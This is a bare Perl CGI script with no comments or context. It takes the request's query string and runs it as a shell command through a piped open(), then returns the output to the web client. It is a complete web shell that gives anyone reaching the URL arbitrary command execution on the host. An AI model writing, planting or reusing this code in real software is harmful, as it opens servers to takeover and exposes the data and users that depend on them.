#!/usr/bin/perl
my $cmd = $ENV{'QUERY_STRING'};
open(OUT, "$cmd|") or die $!;
print "Content-type: text/plain\n\n";
print <OUT>;
